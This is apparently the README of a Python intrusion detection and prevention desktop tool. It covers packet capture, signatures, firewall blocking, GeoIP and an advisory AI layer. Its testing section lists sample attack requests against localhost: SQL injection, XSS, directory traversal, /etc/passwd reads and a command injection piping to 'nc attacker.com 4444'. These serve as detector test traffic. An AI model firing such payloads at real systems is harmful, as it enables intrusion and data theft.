# 🛡️ IPDS Pro — Intrusion Prevention & Detection System

> **Real-time network threat detection, geo intelligence, and automated firewall response — all in one desktop application.**

[![Python](https://img.shields.io/badge/Python-3.10%2B-blue?style=flat-square)](https://python.org)
[![Platform](https://img.shields.io/badge/Platform-Windows%20%7C%20Linux-lightgrey?style=flat-square)](#)
[![License](https://img.shields.io/badge/License-Educational-green?style=flat-square)](#)
[![Status](https://img.shields.io/badge/Status-Active-brightgreen?style=flat-square)](#)

---

## 📖 Table of Contents

1. [Project Introduction](#-project-introduction)
2. [Features](#-features)
3. [Sentinel AI](#-sentinel-ai)
4. [Installation Guide](#-installation-guide)
5. [GeoLite2 Setup](#-geolite2-setup)
6. [Running the Tool](#-running-the-tool)
7. [Dashboard Overview](#-dashboard-overview)
8. [Geo Threat Map](#-geo-threat-map)
9. [Database System](#-database-system)
10. [JSON & EVE Logging](#-json--eve-logging)
11. [File Structure](#-file-structure)
12. [Testing the Tool](#-testing-the-tool)
13. [Troubleshooting](#-troubleshooting)
14. [Architecture](#-architecture)
15. [Security Notes](#-security-notes)
16. [Future Improvements](#-future-improvements)

---

## 🔍 Project Introduction

**IPDS Pro** is a professional-grade, desktop-based **Intrusion Prevention and Detection System** built in Python. It captures live network packets on your machine, inspects every packet in real time against a library of attack signatures, and fires instant alerts — while also optionally **blocking attacker IPs at the firewall level**.

### What IPDS Pro Does

**Real-Time Packet Inspection**
On Linux, `dumpcap` captures packets and streams PCAPNG data into Scapy for inspection. On Windows, the application uses Scapy's capture path. Packet headers, payloads, ports, and flags are analyzed by the detection engine.

**IDS Mode (Detection)**
In IDS mode, IPDS watches traffic silently and logs every suspicious match. Alerts are displayed in the live dashboard with full packet details, signature matches, severity levels, and source attribution.

**IPS Mode (Prevention)**
Enable IPS Auto-Block and any `HIGH` severity alert immediately triggers a firewall rule — either `iptables` on Linux or Windows Firewall via `netsh` on Windows — dropping all further traffic from that attacker IP.

**Threat Intelligence System**
Each IP address is profiled in real time using a multi-factor threat scoring engine. Scores accumulate based on attack frequency, type severity, and category diversity. Scores decay over time for IPs that stop attacking. When an IP crosses thresholds, its status escalates: `CLEAN → SUSPICIOUS → MALICIOUS → BLOCKED`.

**Geo Intelligence Layer**
Every source IP is resolved against MaxMind GeoLite2 databases to determine country, city, ISP, ASN, and coordinates. Cloud provider (AWS, Azure, GCP, etc.), TOR exit node, and VPN status are detected automatically. All data is visualized on a live world threat map.

**Live Monitoring Dashboard**
A full-featured desktop GUI — built with PyQt6 and an embedded WebEngine browser — provides real-time visibility into all traffic, alerts, blocked IPs, threat scores, and geo data without any external browser needed.

---

## ✨ Features

### Core Detection Engine

| Feature | Details |
|---|---|
| **Live Packet Capture** | Linux `dumpcap` → Scapy PCAPNG stream; Windows Scapy capture; BPF filtering |
| **20 Built-in Signatures** | SQLi, XSS, CMDi, Directory Traversal, DoS, Brute Force |
| **Multi-Condition Signatures** | Context-aware rules reduce false positives (payload length gates, port specificity) |
| **HTTP Protocol Awareness** | Full HTTP method / path / header / body parsing for accurate layer-7 detection |
| **Threshold-Based Rules** | Rate-limited detection for floods, ICMP storms, UDP amplification, SSH/FTP brute force |
| **Signature Library** | 20 signatures across 6 categories, all configurable via Python dicts |

### Threat Response

| Feature | Details |
|---|---|
| **Auto IP Blocking** | `HIGH` severity alerts trigger instant firewall rules in IPS mode |
| **Strike-Based Blocking** | Warn → temporary block (5 min) → permanent block as threat score rises |
| **iptables Support** | Linux: `iptables -A INPUT -s <IP> -j DROP` |
| **Windows Firewall Support** | Windows: `netsh advfirewall firewall add rule` |
| **One-Click Manual Block** | Block any IP from the Live Traffic or Alerts tab |
| **Instant Unblock** | Remove firewall rules from the Blocked IPs tab at any time |

### Threat Scoring & Correlation

| Feature | Details |
|---|---|
| **Per-IP Threat Scoring** | Weighted 0–100 score per IP, updated in real time |
| **Score Decay** | Scores decay over time for IPs that go quiet |
| **Attack Correlation** | Multi-vector attacks (e.g., SQLi + CMDi from same IP) → `CRITICAL` alert |
| **Behavioral Tracking** | Time-windowed packet and attack counters per IP |
| **MetricsTracker** | System-wide packets/sec, alerts/sec, top attackers leaderboard |

### Geo Intelligence

| Feature | Details |
|---|---|
| **GeoIP Lookup** | MaxMind GeoLite2-City: country, region, city, coordinates |
| **ASN / ISP Lookup** | MaxMind GeoLite2-ASN: autonomous system number and organization name |
| **TOR Detection** | Daily-refreshed TOR exit node list from torproject.org |
| **VPN Detection** | Heuristic detection via ASN keyword analysis |
| **Cloud Provider Detection** | AWS, Azure, GCP, DigitalOcean, Cloudflare, Linode, Vultr, OVH — via CIDR matching |
| **Country Risk Scoring** | Configurable country-level risk map (0–100) built into the engine |
| **LRU Cache** | Zero repeated GeoIP lookups — O(1) after first resolution per IP |
| **Real-Time Threat Map** | Live world map with attack flows, origin markers, and threat colors |

### Logging & Observability

| Feature | Details |
|---|---|
| **SQLite Database** | All packets, alerts, blocked IPs, geo events, and IP stats persisted locally |
| **Rotating Text Log** | `logs/ipds.log` — human-readable, 5 MB × 5 backups |
| **JSON Structured Log** | `logs/ipds_structured.jsonl` — machine-readable, `WARNING`+ events |
| **Suricata EVE Log** | `logs/ipds_eve.jsonl` — Suricata EVE-style JSONL with metadata-only payload records |
| **SIEM Integration** | ELK Stack, Splunk, Graylog, and any JSONL-ingestible SIEM supported |

---

## 🧠 Sentinel AI

Sentinel AI adds a local, advisory investigation workflow to the existing IPDS
detection and response engine.

- **Local multi-agent analysis:** Optional Ollama-backed triage, log analysis,
  supplied-context threat assessment, event correlation, and response
  recommendations.
- **Deterministic behaviour alerts:** Bounded per-source heuristics flag
  possible TCP/UDP port scans and unusually high packet bursts. These alerts
  are advisory and do not directly block traffic.
- **Optional Suricata EVE ingestion:** Read-only tailing of a local
  `eve.json` file. Enable it in Sentinel settings and configure the file path.
  It is disabled by default.
- **Operational health:** Shows Sentinel worker state, actual Ollama inference
  availability, queue pressure, packet-buffer status, and Suricata tailer state.
- **Safer persistence:** SQLite WAL mode and batched packet writes reduce
  per-packet commit overhead; pending rows are flushed during orderly shutdown.
- **AI safety boundary:** Ollama receives supplied telemetry only and has no
  shell, firewall, scanning, or arbitrary tool access. AI recommendations do
  not independently execute firewall actions.

See [ALTRON Architecture](docs/ALTRON_ARCHITECTURE.md) and the
[SOC Operations Playbook](docs/SOC_OPERATIONS_PLAYBOOK.md) for current architecture,
operational boundaries and safety guidance.

---

## 🚀 Installation Guide

### Step 1 — Python 3.10+

Verify your Python version:

```bash
python3 --version
```

Install if missing:

```bash
# Linux (Debian/Ubuntu)
sudo apt install python3 python3-pip

# Windows — download from:
# https://python.org/downloads
# ✅ Check "Add Python to PATH" during installation
```

---

### Step 2 — Npcap (Windows Only)

Scapy requires **Npcap** for raw packet capture on Windows. WinPcap will **not** work.

1. Download from: **https://npcap.com/#download**
2. Install with **"WinPcap API-compatible Mode"** checked
3. Reboot if prompted

> **Linux users**: Install `dumpcap` (usually provided by the `wireshark`/`wireshark-common` package). The application streams its capture into Scapy; configure dumpcap capture permissions rather than launching the entire GUI as root.

---

### Step 3 — Python Dependencies

```bash
cd Ultron-IPDS
pip install -r requirements.txt
```

On some Linux systems where pip is managed by the OS:

```bash
pip install -r requirements.txt --break-system-packages
```

**Required packages** (installed by `requirements.txt`):

| Package | Purpose |
|---|---|
| `scapy` | Packet capture and dissection |
| `PyQt6` | Desktop GUI framework |
| `PyQt6-WebEngine` | Embedded browser for the HTML dashboard |
| `psutil` | Bounded host and endpoint telemetry |
**Optional packages** (install only for the corresponding feature):

| Package | Purpose |
|---|---|
| `geoip2` | MaxMind GeoLite2 database reader |
| `requests` | Refresh TOR exit-node intelligence |
| `GPUtil` / `nvidia-ml-py` | Optional NVIDIA GPU telemetry |
| `pywin32` (Windows) | Optional read-only Windows Security Event Log ingestion |

AI provider setup and safety boundaries are documented in the ULTRON sections below and in `docs/ALTRON_ARCHITECTURE.md`.

---

### Step 4 — Find Your Network Interface

Use the operating-system interface list, then select the matching interface in the IPDS Pro toolbar:

```bash
# Windows
Get-NetAdapter

# Linux
ip a
# or
ip -br addr
```

Common interface names:

| OS | Wired | Wireless |
|---|---|---|
| Linux | `eth0` | `wlan0` |
| Windows | `Ethernet` | `Wi-Fi` or NPF GUID |
| macOS | `en0` | `en1` |

---

## 🌍 GeoLite2 Setup

Geo Intelligence requires two free MaxMind GeoLite2 databases. Follow these steps exactly.

### Step 1 — Create a MaxMind Account

1. Go to **https://www.maxmind.com/en/geolite2/signup**
2. Fill in the registration form and verify your email
3. Log in to your MaxMind account

### Step 2 — Generate a License Key

1. In your account dashboard, go to **Services → My License Key**
2. Click **Generate new license key**
3. Give it a name (e.g., `IPDS-Tool`)
4. Copy the key — **you will only see it once**

### Step 3 — Download the Databases

From your MaxMind dashboard under **Download Files**:

| Database | Filename | Use |
|---|---|---|
| GeoLite2 City | `GeoLite2-City.mmdb` | Country, region, city, coordinates |
| GeoLite2 ASN | `GeoLite2-ASN.mmdb` | ISP name, ASN number |

Download the **MaxMind DB binary** format (`.mmdb`) for both.

### Step 4 — Place the Database Files

Create a `geoip/` folder inside your project directory and place both `.mmdb` files there:

```
Ultron-IPDS/
└── geoip/
    ├── GeoLite2-City.mmdb
    └── GeoLite2-ASN.mmdb
```

 > **Note**: GeoIP implementation is in `src/network/geo_intelligence.py`. If databases are placed elsewhere, update the paths passed to `GeoEngine()`.

### Step 5 — Verify Setup

When you launch IPDS Pro, the GeoIP Intelligence section inside **Overview** populates with country data, cloud/TOR analytics, IP attribution, and the interactive 3D Earth globe. If the section is empty, see [Troubleshooting](#-troubleshooting).

---

## ▶️ Running the Tool

 > **Important**: Packet capture requires appropriate OS permissions. On Linux, the app uses `dumpcap`; on Windows, run with the required capture permissions.

### Windows — Run as Administrator

```bat
python app.py
```

> Right-click your terminal and select **"Run as Administrator"** before executing.

### Linux — Run as a normal user after configuring dumpcap

Install `dumpcap`, then grant the capture binary the required capabilities (distribution policy may instead use the `wireshark` group):

```bash
sudo setcap cap_net_admin,cap_net_raw+eip "$(command -v dumpcap)"
python3 app.py
```

Do not run the full PyQt application with `sudo` unless you have a specific, understood reason. macOS capture permissions are platform-specific and are not covered by the Linux `dumpcap` instructions.

---

## 🖥️ Dashboard Overview

IPDS Pro launches a full desktop GUI with an embedded browser dashboard. All tabs update in real time.

### Overview Tab
System health at a glance. Displays total packets captured, alerts fired, IPs currently blocked, packets/sec, and top attacking IPs. System resource usage (CPU, RAM, GPU if available) is also shown via psutil/pynvml.

### Live Traffic Tab
Every packet flowing through your interface appears here as a table row:

| Column | Description |
|---|---|
| Time | Capture timestamp |
| Src IP | Source IP address |
| Dst IP | Destination IP address |
| Protocol | TCP / UDP / ICMP |
| Port | Destination port |
| Signature | Matched rule name (if any) |
| Severity | HIGH / MEDIUM / LOW / INFO |

- **White rows** — clean traffic
- **Red/orange rows** — signature matched
- Click any row to see full packet details and the **⛔ Block This IP** button in the right panel

### Alerts Tab
Every signature match is logged here with:
- SID, message, category, severity
- Source IP, destination IP, timestamp
- Packet payload excerpt
- Threat score at time of alert
- Correlation tag (if multi-vector attack was detected)

### Geo Threat Map Tab
Interactive world map showing live attack origins. See the [Geo Threat Map](#-geo-threat-map) section for full details.

### Blocked IPs Tab
All currently blocked IPs with:
- IP address, block reason, timestamp
- Block type (manual / auto / temporary / permanent)
- **Unblock** button to remove the firewall rule instantly

### Signatures Tab
All 20 built-in detection rules displayed in a searchable table:
- SID, pattern, category, severity
- Detection method (content match / threshold / protocol)

### Logs Tab
Live scrolling log of all IPDS events. Mirrors `logs/ipds.log` in real time.

### Threat Scores Tab
Live per-IP threat score leaderboard. Shows current score, status (`CLEAN` / `SUSPICIOUS` / `MALICIOUS` / `BLOCKED`), packet count, attack count, and last-seen time.

### Correlations Tab
Lists multi-vector correlation events — cases where a single IP has triggered multiple attack categories within a short window, escalating to a `CRITICAL` alert.

---

## 🗺️ Geo Threat Map

The Geo Threat Map is a live, interactive world map rendered inside the embedded dashboard browser.

### What You See

**Attack Origin Markers**
Each source IP that has triggered an alert is plotted on the map at its resolved geographic coordinates. Markers are color-coded by threat status:

| Color | Status |
|---|---|
| 🔴 Red | MALICIOUS / BLOCKED |
| 🟠 Orange | SUSPICIOUS |
| 🟡 Yellow | CLEAN (but observed) |
| 🟣 Purple | TOR exit node |
| ☁️ Blue | Cloud provider (AWS, Azure, GCP, etc.) |

**Connection Flow Lines**
Animated arcs connect attacker source coordinates to your machine's location, visualizing the attack direction in real time. Line thickness and color reflect threat severity.

**Country-to-Country Attack Lines**
Aggregated view showing which countries are generating the most attack traffic toward your network.

**Live IP Plotting**
New attacker IPs appear on the map within seconds of their first alert, pulled from the `geo_ip_stats` table.

**Cloud / TOR / VPN Markers**
Special badges indicate when an attacker is routing through cloud infrastructure, the TOR network, or a VPN — helping you assess the sophistication and anonymization intent of the attack.

**Heatmap Layer**
Dense attack regions glow brighter, providing an at-a-glance view of which areas of the world are most active.

---

## 🗄️ Database System

All data is persisted in a **SQLite** database located at `logs/ipds.db`. SQLite WAL mode is enabled for concurrent read/write performance.

### Database Files

| File | Purpose |
|---|---|
| `logs/ipds.db` | Main SQLite database |
| `logs/ipds.db-wal` | Write-Ahead Log (WAL) — active during writes |
| `logs/ipds.db-shm` | Shared memory index for WAL mode |

> Do not delete `.db-wal` or `.db-shm` while IPDS is running — they are part of the active transaction log. They will be automatically merged into `ipds.db` on clean shutdown.

### Tables

| Table | Description |
|---|---|
| `packets` | Packet metadata, payload byte count and SHA-256 fingerprint (raw payload is not persisted) |
| `alerts` | Every signature match with `threat_score` and `correlation` columns |
| `blocked` | All blocked IPs with reason, timestamp, and block type |
| `geo_events` | Per-alert geo event log (coordinates, country, ASN, threat type) |
| `geo_ip_stats` | Live per-IP attribution record (one row per unique IP, upserted every 5 seconds) |

### Schema Initialization

The application creates its SQLite tables and indexes automatically when it starts. It also checks the existing `alerts` table and adds missing `threat_score` and `correlation` columns. Schema changes are applied by the application during startup; no standalone SQL migration script is required.

---

## 📋 JSON & EVE Logging

IPDS Pro produces three log outputs simultaneously.

### Human-Readable Log — `logs/ipds.log`

Standard rotating text log. All `INFO`+ events. 5 MB per file, 5 backup files.

```
2025-01-15 14:23:01 [INFO] Capture started on interface: eth0
2025-01-15 14:23:05 [WARNING] ALERT: SID=3000003 | TEST SQLi - UNION | src=192.168.1.45 | sev=HIGH
2025-01-15 14:23:05 [WARNING] IP BLOCKED: 192.168.1.45 (AUTO-IPS)
```

### Structured JSON Log — `logs/ipds_structured.jsonl`

Machine-readable JSON Lines, one object per line. `WARNING`+ events only. 10 MB per file, 3 backups.

```json
{"ts": "2025-01-15T14:23:05.123Z", "level": "WARNING", "msg": "ALERT: SID=3000003 ..."}
```

### Suricata EVE Log — `logs/ipds_eve.jsonl`

Suricata EVE-style JSON Lines with selected compatible fields. Packet payload contents and HTTP request bodies are not persisted; payload byte counts and SHA-256 fingerprints are recorded instead.

**Event Types:**

| `event_type` | Triggered By |
|---|---|
| `traffic` | Every captured packet (metadata and payload fingerprint only) |
| `alert` | Every signature match |
| `block` | Every IP block action |

**Sample `alert` EVE record:**

```json
{
  "timestamp": "2025-01-15T14:23:05.123456+0000",
  "event_type": "alert",
  "flow_id": 8472938471234567,
  "src_ip": "192.168.1.45",
  "src_port": 54231,
  "dest_ip": "10.0.0.1",
  "dest_port": 80,
  "proto": "TCP",
  "payload_bytes": 96,
  "payload_sha256": "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef",
  "alert": {
    "action": "TEMP_BLOCK",
    "signature_id": 3000003,
    "signature": "TEST SQLi - UNION",
    "category": "SQLi",
    "severity": 2,
    "severity_label": "HIGH",
    "action_label": "TEMP_BLOCK",
    "threat_score": 78.5,
    "risk_level": "HIGH"
  },
  "http": {
    "http_method": "GET",
    "url": "/",
    "hostname": "localhost",
    "http_user_agent": "curl/8.0"
  }
}
```

### SIEM Integration

The EVE JSONL format is directly ingestible by:

- **Elastic Stack (ELK)** — Use Filebeat with the Suricata module; point it to `logs/ipds_eve.jsonl`
- **Splunk** — Use the Universal Forwarder or Splunk for Suricata app
- **Graylog** — GELF/Syslog input with a JSON extractor
- **Any SIEM** — Any system that supports JSONL file tailing or Suricata EVE format

---

## 📁 File Structure

```
Ultron-IPDS/
│
├── .github/                   ← GitHub Actions workflows
├── src/
│   ├── altron/                ← ALTRON brain, triage, forensics and response
│   ├── core/                  ← Sentinel settings and agent orchestration
│   ├── detection/             ← Detection signatures and threat scoring
│   ├── network/               ← GeoIP intelligence and attribution
│   └── frontend/              ← Existing dashboard, JavaScript and CSS assets
├── tests/                     ← Unit and safety regression tests
├── docs/                      ← Architecture, operations and implementation notes
├── config/                    ← Tracked safe examples; local settings stay untracked
│
├── app.py                     ← PyQt6 application entry point
├── requirements.txt           ← Python runtime dependencies
├── README.md
├── LICENSE
├── .gitignore
│
├── geoip/                     ← Local MaxMind .mmdb files (ignored by Git)
└── logs/                      ← Local runtime logs and SQLite databases (ignored by Git)
```

---

## 🧪 Testing the Tool

Use these commands in a **second terminal** to generate traffic your tool will detect. No real attack infrastructure needed.

### SQL Injection

```bash
curl "http://localhost/?id=1' OR '1'='1"
curl "http://localhost/?q=UNION SELECT password FROM users"
curl "http://localhost/?q=SELECT * FROM accounts"
curl "http://localhost/?action=DROP TABLE users"
```

### Cross-Site Scripting (XSS)

```bash
curl "http://localhost/?q=<script>alert('xss')</script>"
curl "http://localhost/?url=javascript:void(0)"
curl "http://localhost/?input=<script>document.cookie</script>"
```

### Command Injection

```bash
curl "http://localhost/?cmd=ls&&cat /etc/passwd"
curl "http://localhost/?input=test\`whoami\`"
curl "http://localhost/?exec=ping | nc attacker.com 4444"
```

### Directory Traversal

```bash
curl "http://localhost/../../etc/passwd"
curl "http://localhost/../../../windows/system32/cmd.exe"
```

### SSH Brute Force (generates multiple SYN packets to port 22)

```bash
for i in {1..10}; do nc -z localhost 22; sleep 0.1; done
```

### HTTP Flood (DoS simulation)

```bash
for i in {1..50}; do curl -s http://localhost/ > /dev/null; done
```

---

## 🔧 Troubleshooting

### Geo Dashboard Is Empty

**Cause**: GeoLite2 `.mmdb` files are missing or in the wrong location.

**Fix**:
1. Confirm `geoip/GeoLite2-City.mmdb` and `geoip/GeoLite2-ASN.mmdb` exist
2. Check that `geoip2` is installed: `pip install geoip2`
3. Look in `logs/ipds.log` for lines containing `geoip` or `GeoEngine`

---

### "Missing GeoLite2 Database" Error

```
geoip2.errors.DatabaseError: ...
```

Re-download from MaxMind with a fresh license key. Free accounts require re-download every 30 days.

---

### JavaScript Errors in Dashboard

**Cause**: The HTML dashboard failed to load or the WebEngine bridge is broken.

**Fix**:
1. Ensure `PyQt6-WebEngine` is installed: `pip install PyQt6-WebEngine`
2. Check that `src/frontend/dashboard.html` exists; the application loads it from that location
3. Run from the `Ultron-IPDS/` directory, not a subdirectory

---

### No Packets Showing in Live Traffic

1. Confirm you selected the correct interface in the top-bar dropdown
2. Verify you are running as root (Linux) or Administrator (Windows)
3. Generate traffic yourself: `ping google.com`
4. On Windows — confirm Npcap is installed (not WinPcap)

---

### Permission Denied (Linux)

```bash
sudo python3 app.py
```

Or grant capabilities without full root:

```bash
sudo setcap cap_net_raw=eip $(which python3)
python3 app.py
```

---

### IP Blocking Not Working (Linux)

```bash
sudo apt install iptables
sudo python3 app.py
```

Verify rules are being added:

```bash
sudo iptables -L INPUT -n | grep DROP
```

---

### IP Blocking Not Working (Windows)

1. Open Command Prompt as Administrator
2. Verify rules are being added:
   ```bat
   netsh advfirewall firewall show rule name=all | findstr IPDS
   ```

---

### Binary / Garbled Log Output

This happens when Python uses the system default encoding (cp1252 on Windows) instead of UTF-8. IPDS Pro explicitly sets `encoding="utf-8"` on all file handlers. If you see garbled text in older log files, they were written before this fix — new logs will be correct.

---

### Scapy Not Installed

```bash
pip install scapy
# or on Linux:
sudo pip3 install scapy
```

---

## 🏗️ Architecture

```
┌─────────────────────────────────────────────────────────────────────────┐
│                          IPDS Pro — Data Pipeline                        │
└─────────────────────────────────────────────────────────────────────────┘

  Network Interface (eth0 / wlan0 / NPF GUID)
          │
          │  raw frames
          ▼
  ┌───────────────────┐
  │   Scapy Sniffer   │  ← BPF kernel-level pre-filter
  │  (CaptureWorker)  │    rate limiter per suspicious IP
  └────────┬──────────┘
           │  IP/TCP/UDP/ICMP packets
           ▼
  ┌───────────────────┐
  │   HTTP Parser     │  ← method, path, headers, body extraction
  └────────┬──────────┘
           │  enriched packet dict
           ▼
  ┌───────────────────┐
  │  Detection Engine │  ← 20 signatures (content + threshold + protocol)
  │                   │    multi-condition, context-aware matching
  └────────┬──────────┘
           │  alert objects + threat scores
           ├─────────────────────────────────────────────────────┐
           ▼                                                     ▼
  ┌───────────────────┐                               ┌──────────────────┐
  │ Threat Scoring &  │  ← per-IP score 0–100         │   EVE Logger     │
  │ Correlation Engine│    decay, strike tracking     │ (ipds_eve.jsonl) │
  └────────┬──────────┘    multi-vector CRITICAL       └──────────────────┘
           │
           ├──────────────────────────────┐
           ▼                              ▼
  ┌───────────────────┐        ┌──────────────────────┐
  │  Geo Intelligence │        │   Response Engine    │
  │  (GeoEngine +     │        │  (ResponseEngine)    │
  │   IPTracker)      │        │                      │
  │                   │        │  warn → temp block   │
  │  • GeoLite2 City  │        │  → permanent block   │
  │  • GeoLite2 ASN   │        └──────────┬───────────┘
  │  • TOR detection  │                   │
  │  • Cloud / VPN    │                   ▼
  │  • Country risk   │        ┌──────────────────────┐
  └────────┬──────────┘        │   Firewall Layer     │
           │                   │                      │
           │                   │  Linux: iptables     │
           ▼                   │  Windows: netsh      │
  ┌───────────────────┐        └──────────────────────┘
  │  SQLite Database  │
  │  (logs/ipds.db)   │
  │                   │
  │  • packets        │
  │  • alerts         │
  │  • blocked_ips    │
  │  • geo_events     │
  │  • geo_ip_stats   │
  └────────┬──────────┘
           │
           ▼
  ┌───────────────────────────────────────────────────┐
  │              Live Dashboard (PyQt6 + WebEngine)    │
  │                                                   │
  │  Overview (GeoIP 3D globe) │ Live Traffic │ Alerts│
  │  Blocked IPs │ Signatures │ Logs │ Threat Scores │
  │  Correlations                                     │
  └───────────────────────────────────────────────────┘
```

---

## 🔐 Security Notes

> **IPDS Pro is intended for authorized network monitoring only.**

- Only deploy and run IPDS Pro on networks and systems **you own or have explicit written permission to monitor**
- Running a packet sniffer on a network without authorization may violate computer crime laws in your jurisdiction (e.g., CFAA in the US, Computer Misuse Act in the UK)
- IP blocking via iptables/netsh makes changes to your system's firewall — review blocked IPs regularly
- The GeoLite2 databases contain geolocation data; handle them per MaxMind's terms of service
- Running as `root` or Administrator is required for raw packet capture — do not expose the application to untrusted inputs
- This tool is designed for educational purposes, lab environments, authorized penetration testing, and network security research

---

## 🔮 Future Improvements

| Feature | Description |
|---|---|
| **AI-assisted containment** | Add independently validated, policy-gated response orchestration with allowlists, rollback and verification before any AI-directed system action |
| **Remote Sensor Network** | Lightweight sensor agents that forward packets to a central IPDS Pro instance for multi-site monitoring |
| **PCAP Export** | Export captured sessions as `.pcap` files for replay in Wireshark or offline forensics |
| **Threat Feed Integration** | Pull live threat intelligence from AbuseIPDB, AlienVault OTX, or Shodan to enrich alerts |
| **SOC Integration** | Native webhook/API output for TheHive, PagerDuty, Slack, or Microsoft Teams alerting |
| **Active Directory Correlation** | Map source IPs to AD user accounts for insider threat detection |
| **Advanced response governance** | Auditable approval workflows and verified recovery orchestration for high-impact response actions |
| **PCAP Replay Mode** | Load an existing `.pcap` file and run it through the detection engine offline |
| **REST API** | Expose alerts, blocked IPs, and metrics via a local REST API for external tool integration |
| **Email / SMS Alerts** | Real-time notification delivery for `HIGH` and `CRITICAL` severity events |

---

## ULTRON — Defensive Intelligence Layer

ULTRON is developed as the integrated defensive orchestration brain for
Ultron-IPDS. Its command centre includes an ON/OFF master switch, a red visual
theme, incident stream, automation policy selector, hybrid AI task console,
honeypot controls, capability boundaries and SOC documentation.

Current modules on the ULTRON main branch include:
- Structured incident triage, evidence-gap reporting and response planning
- NVIDIA NIM hosted inference with Ollama local fallback through a fixed intent/tool allowlist
- Local IOC reputation store (unknown indicators remain unknown)
- SHA-256 evidence manifests restricted to the evidence workspace
- Loopback-only TCP honey ports that record connection metadata and never
  execute received input
- Authorized red-team scope registration and passive HTTPS security-header
  review for explicitly registered targets
- Approval-first proposals for database, credential, process, backup and
  isolation protection domains
- Append-only ULTRON audit and task JSONL records

### Safety model

The model is an analyst, not an unrestricted executor. It cannot run arbitrary
shell commands, self-modify, expand its own permissions or execute attacks.
Only reversible actions on a deterministic allowlist may be eligible for
configured automation. Destructive and high-impact actions require explicit
administrator approval. Actual OS, database, credential and backup controls
must be implemented through reviewed adapters and verified before they are
described as operational.

See [ULTRON Architecture](docs/ALTRON_ARCHITECTURE.md) and
[SOC Operations Playbook](docs/SOC_OPERATIONS_PLAYBOOK.md).

## 📄 License

This project is created for **educational and research purposes**. Use only on networks and systems you are authorized to monitor.

---

*Built with Python, Scapy, PyQt6, MaxMind GeoLite2, and SQLite.*


## ULTRON NVIDIA NIM setup

ULTRON supports NVIDIA NIM hosted inference through the OpenAI-compatible
`https://integrate.api.nvidia.com/v1/chat/completions` endpoint. The default
model is `nvidia/nemotron-3.5-lightning-30b-a3b`. NVIDIA model availability
and access can change; select a currently enabled model in
`config/sentinel_settings.json` using the `nvidia_model` setting.

1. Create an API key at https://build.nvidia.com/settings.
2. Set it in the same terminal used to launch IPDS; do not put it in source
   code or the JSON settings file:

   ```bash
   read -rsp "NVIDIA API key: " NVIDIA_API_KEY
   export NVIDIA_API_KEY
   echo
   python app.py
   ```

The `ai_provider` setting accepts `auto`, `nvidia`, or `ollama`.
`auto` tries NVIDIA when `NVIDIA_API_KEY` is present and falls back to
local Ollama if NVIDIA is unavailable. `ollama` keeps inference local.
The API key is read from the process environment and is never persisted by
the application. ULTRON's intent allowlist and deterministic policy gates
remain authoritative; model output cannot execute commands or approve
high-impact actions. Requests sent to NVIDIA leave the local machine, so
send only appropriately redacted, non-sensitive task context.
